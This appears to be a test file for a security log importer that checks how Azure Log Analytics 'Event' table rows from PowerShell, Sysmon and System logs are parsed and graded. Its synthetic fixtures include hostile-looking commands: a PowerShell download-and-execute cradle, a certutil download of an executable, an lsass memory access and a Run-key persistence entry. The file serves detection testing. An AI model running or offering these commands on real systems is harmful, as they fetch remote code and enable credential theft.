import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { azureEventTableRow } from "../../src/analysis/azureEventTableRow.js";
import { detectImportKind } from "../../src/analysis/importDetect.js";
import { parseSiemExport, type SiemEvent } from "../../src/analysis/siemImport.js";
import { parseSiemJsonLinesFile } from "../../src/analysis/siemJsonLinesFile.js";

// The Azure Log Analytics `Event` table: Windows logs other than Security. The log's name is in
// `EventLog`, the message in `RenderedDescription`, and the event's own XML sits in `EventData` inside a
// `<DataItem>` wrapper. Synthetic rows only.

const NS = 'xmlns="http://schemas.microsoft.com/win/2004/08/events/event"';
const escape = (v: string): string => v.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
const data = (fields: Record<string, string>): string =>
  Object.entries(fields)
    .map(([k, v]) => `<Data Name="${k}">${escape(v)}</Data>`)
    .join("");
const wrap = (inner: string): string =>
  `<DataItem Type="System.XmlData" time="2026-03-04T10:15:01.1234567Z" sourceHealthServiceId="00000000-0000-0000-0000-000000000001">${inner}</DataItem>`;

const PS = "Microsoft-Windows-PowerShell/Operational";
const SYSMON = "Microsoft-Windows-Sysmon/Operational";
const row = (
  log: string,
  eid: number,
  fields: Record<string, string>,
  over: Record<string, unknown> = {},
) => ({
  TimeGenerated: "2026-03-04T10:15:01.1234567Z",
  Computer: "files-01.example.test",
  EventLog: log,
  Source: log.split("/")[0],
  EventID: eid,
  EventLevelName: "Information",
  UserName: "EXAMPLE\\acting.admin",
  Message: "",
  RenderedDescription: "rendered text",
  ParameterXml: Object.values(fields)
    .map((v) => `<Param>${escape(v)}</Param>`)
    .join(""),
  EventData: wrap(`<EventData ${NS}>${data(fields)}</EventData>`),
  Type: "Event",
  ...over,
});
/** The same event as winlogbeat writes it. */
const plain = (log: string, eid: number, fields: Record<string, string>) => ({
  "@timestamp": "2026-03-04T10:15:01.1234567Z",
  computer_name: "files-01.example.test",
  channel: log,
  event_id: eid,
  message: "rendered text",
  event_data: fields,
});
const parse = (...rows: object[]): SiemEvent[] =>
  parseSiemExport(JSON.stringify(rows), { minSeverity: "Info" }).events;
const facts = (e: SiemEvent) => ({
  description: e.description,
  severity: e.severity,
  mitre: e.mitreTechniques,
  message: e.message,
  process: e.canonical?.process,
  network: e.canonical?.network,
  registry: e.canonical?.registry,
  time: e.timestamp,
});

const LSASS = {
  UtcTime: "2026-03-04 10:15:01.120",
  SourceProcessId: "4711",
  SourceImage: "C:\\Temp\\tool.exe",
  TargetImage: "C:\\Windows\\system32\\lsass.exe",
  GrantedAccess: "0x1010",
  CallTrace: "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Temp\\tool.exe+1a2b",
};
const EVENTS: [string, string, number, Record<string, string>][] = [
  [
    "a script block",
    PS,
    4104,
    {
      MessageNumber: "1",
      MessageTotal: "1",
      ScriptBlockText: "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a?x=1&y=<2>')",
    },
  ],
  [
    "a pipeline",
    PS,
    4103,
    { ContextInfo: "Severity = Informational", Payload: 'CommandInvocation(Get-Date): "Get-Date"' },
  ],
  [
    "a process start",
    SYSMON,
    1,
    {
      UtcTime: "2026-03-04 10:15:01.120",
      ProcessId: "4711",
      Image: "C:\\Windows\\System32\\certutil.exe",
      CommandLine: "certutil -urlcache -f http://203.0.113.9/a.exe C:\\Temp\\a.exe",
      ParentImage: "C:\\Windows\\System32\\cmd.exe",
    },
  ],
  [
    "a connection",
    SYSMON,
    3,
    {
      UtcTime: "2026-03-04 10:15:01.120",
      Image: "C:\\Temp\\tool.exe",
      DestinationIp: "203.0.113.9",
      DestinationPort: "443",
    },
  ],
  ["an lsass read", SYSMON, 10, LSASS],
  [
    "a registry write",
    SYSMON,
    13,
    {
      UtcTime: "2026-03-04 10:15:01.120",
      Image: "C:\\Temp\\tool.exe",
      TargetObject: "HKLM\\SOFTWARE\\Example\\Run",
      Details: "C:\\Temp\\tool.exe",
    },
  ],
  [
    "a service install",
    "System",
    7045,
    {
      ServiceName: "ExampleSvc",
      ImagePath: "C:\\Temp\\tool.exe",
      ServiceType: "user mode service",
      StartType: "auto start",
      AccountName: "LocalSystem",
    },
  ],
];

describe("Azure Event table rows", () => {
  it.each(EVENTS)("read like the same event from any other export: %s", (_name, log, eid, fields) => {
    const [azure] = parse(row(log, eid, fields));
    const [other] = parse(plain(log, eid, fields));
    expect(facts(azure)).toEqual(facts(other));
    expect(azure.description).toContain(`(EID ${eid})`);
  });

  it("grades what the event says, and leaves routine telemetry at Info", () => {
    expect(parse(row(SYSMON, 10, LSASS))[0].severity).toBe("High");
    expect(parse(row(PS, 4103, EVENTS[1][3]))[0].severity).toBe("Info");
  });

  it("decodes XML text once", () => {
    const [e] = parse(row(PS, 4104, { ScriptBlockText: "Write-Host '&lt;b&gt;' </EventData></DataItem>" }));
    expect(e.description).toContain("'&lt;b&gt;' </EventData></DataItem>");
  });

  it("reads a log-cleared record, whose fields are in UserData", () => {
    const xml = wrap(
      `<UserData ${NS}><LogFileCleared><SubjectUserName>acting.admin</SubjectUserName><Channel>System</Channel></LogFileCleared></UserData>`,
    );
    const [e] = parse(row("System", 104, {}, { EventData: xml, Source: "Microsoft-Windows-Eventlog" }));
    expect(e.severity).toBe("High");
    expect(e.description).toContain("(EID 104)");
  });

  it("reads the file-sharing logs, which put an EventData block inside UserData", () => {
    const xml = wrap(
      `<UserData ${NS}><EventData xmlns="Smb2Namespace"><ClientName>\\\\192.0.2.7</ClientName><SessionID>0x1</SessionID></EventData></UserData>`,
    );
    const rec = row("Microsoft-Windows-SMBServer/Security", 1006, {}, { EventData: xml });
    expect(azureEventTableRow(rec).Channel).toBe("Microsoft-Windows-SMBServer/Security");
    const [e] = parse(rec);
    expect(e.description).toContain("(EID 1006)");
    expect(e.severity).toBe("Info");
  });

  it("reads an event that has no fields", () => {
    const [e] = parse(row("System", 6005, {}, { EventData: wrap(`<EventData ${NS}/>`) }));
    expect(e.description).toContain("(EID 6005)");
  });

  it("keeps the record time when UtcTime disputes it", () => {
    const [e] = parse(row(SYSMON, 10, { ...LSASS, UtcTime: "2026-03-01 10:15:01.120" }));
    expect(e.timestamp.startsWith("2026-03-04T10:15:01")).toBe(true);
    expect(e.description).toContain("disagrees with the record time");
  });

  it("keeps two scripts, and one script on two hosts, as separate events", () => {
    const script = (text: string, host = "files-01") =>
      row(PS, 4104, { ScriptBlockText: text }, { Computer: `${host}.example.test` });
    expect(parse(script("Get-A"), script("Get-B"), script("Get-A", "files-02"))).toHaveLength(3);
  });

  it("gives the same events from the whole text and from the disk reader", async () => {
    const rows = EVENTS.map(([, log, eid, fields]) => JSON.stringify(row(log, eid, fields)));
    const text = `${rows.join("\n")}\n`;
    const dir = await mkdtemp(join(tmpdir(), "azure-event-"));
    try {
      const path = join(dir, "Event.jsonl");
      await writeFile(path, text);
      const disk = await parseSiemJsonLinesFile(path, { minSeverity: "Info" });
      const whole = parseSiemExport(text, { minSeverity: "Info" });
      expect(disk?.events).toEqual(whole.events);
      expect(disk?.iocs).toEqual(whole.iocs);
      expect(disk?.kept).toBe(EVENTS.length);
    } finally {
      await rm(dir, { recursive: true, force: true });
    }
  });

  it("is recognised as a SIEM export on upload", () => {
    const lines = EVENTS.map(([, log, eid, fields]) => JSON.stringify(row(log, eid, fields)));
    expect(detectImportKind("Event.jsonl", lines.join("\n"))).toBe("siem");
    expect(detectImportKind("export.json", `[${lines.join(",")}]`)).toBe("siem");
  });
});

describe("rows left as they were", () => {
  const good = row(PS, 4104, { ScriptBlockText: "Get-Date" });
  it.each([
    ["another table", { ...good, Type: "SecurityEvent" }],
    ["no event id", { ...good, EventID: undefined }],
    ["an event id that is no number", { ...good, EventID: "n/a" }],
    ["no log name", { ...good, EventLog: " " }],
    ["a log name already under another key", { ...good, Channel: "Security" }],
    ["broken XML", { ...good, EventData: good.EventData.slice(0, -20) }],
    ["XML that is not an event", { ...good, EventData: wrap("<Other>1</Other>") }],
    ["a log name under the other spelling", { ...good, channel: "", Channel: "Security" }],
    [
      "a comment that holds a field",
      { ...good, EventData: wrap(`<EventData ${NS}><!-- <Data Name="A">x</Data> --></EventData>`) },
    ],
    [
      "CDATA",
      { ...good, EventData: wrap(`<EventData ${NS}><Data Name="A"><![CDATA[x</Data>]]></Data></EventData>`) },
    ],
    [
      "a comment in UserData",
      { ...good, EventData: wrap(`<UserData ${NS}><A><!-- <B>x</B> --></A></UserData>`) },
    ],
    [
      "UserData inside UserData",
      { ...good, EventData: wrap(`<UserData ${NS}><UserData><A>x</A></UserData></UserData>`) },
    ],
    [
      "text between the fields",
      { ...good, EventData: wrap(`<EventData ${NS}>x<Data Name="A">x</Data></EventData>`) },
    ],
    ["two events in one wrapper", { ...good, EventData: wrap(`<EventData ${NS}/><EventData ${NS}/>`) }],
    ["fields only as a list without names", { ...good, EventData: "" }],
    ["fields already read", { ...good, EventData: { ScriptBlockText: "Get-Date" } }],
  ])("%s", (_name, rec) => {
    expect(azureEventTableRow(rec)).toBe(rec);
  });

  it("uses the rendered text when an empty message is spelled in lower case", () => {
    const { Message: _message, ...rest } = good;
    const [e] = parse({ ...rest, message: "" });
    expect(e.message).toBe("rendered text");
  });

  it.each([
    ["unclosed fields", (n: number) => wrap(`<EventData ${NS}>${'<Data Name="A">'.repeat(n)}</EventData>`)],
    ["unclosed tags", (n: number) => wrap(`<UserData ${NS}>${"<a".repeat(n)}</UserData>`)],
    ["a long run of spaces", (n: number) => wrap(`<EventData ${NS}>${" ".repeat(n)}x</EventData>`)],
    ["no end", (n: number) => `<DataItem Type="x">${" ".repeat(n)}`],
  ])("damaged XML is refused quickly: %s", (_name, xml) => {
    const rec = { ...good, EventData: xml(400_000) };
    const start = performance.now();
    expect(azureEventTableRow(rec)).toBe(rec);
    expect(performance.now() - start).toBeLessThan(1000);
  });

  it("still reaches the case when it cannot be decoded", () => {
    const [e] = parse({ ...good, EventData: "" });
    expect(e.severity).toBe("Low");
    expect(e.description).toContain("rendered text");
  });

  it("the row itself is never changed, and a written message is kept", () => {
    const before = JSON.stringify(good);
    const view = azureEventTableRow({ ...good, Message: "own message" });
    azureEventTableRow(good);
    expect(JSON.stringify(good)).toBe(before);
    expect(view.Message).toBe("own message");
    expect(view.RenderedDescription).toBe("rendered text");
  });

  it("reads a row whose export left the table's name out", () => {
    const { Type: _type, ...rest } = good;
    expect(azureEventTableRow(rest).Channel).toBe(PS);
  });
});
